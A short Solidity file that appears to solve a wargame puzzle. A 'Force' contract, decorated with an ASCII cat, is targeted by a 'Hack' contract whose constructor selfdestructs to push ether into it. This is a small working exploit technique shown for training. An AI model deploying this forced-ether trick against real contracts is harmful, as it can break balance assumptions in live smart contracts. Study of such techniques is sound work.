// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// make the balance of the contract greater than zero

contract Force {
    /*
                   MEOW ?
         /\_/\   /
    ____/ o o \
    /~____  =ø= /
    (______)__m_m)
                   */
}

// Hack

contract Hack {
    constructor(address payable  _target) payable {
        selfdestruct(_target);
    }
}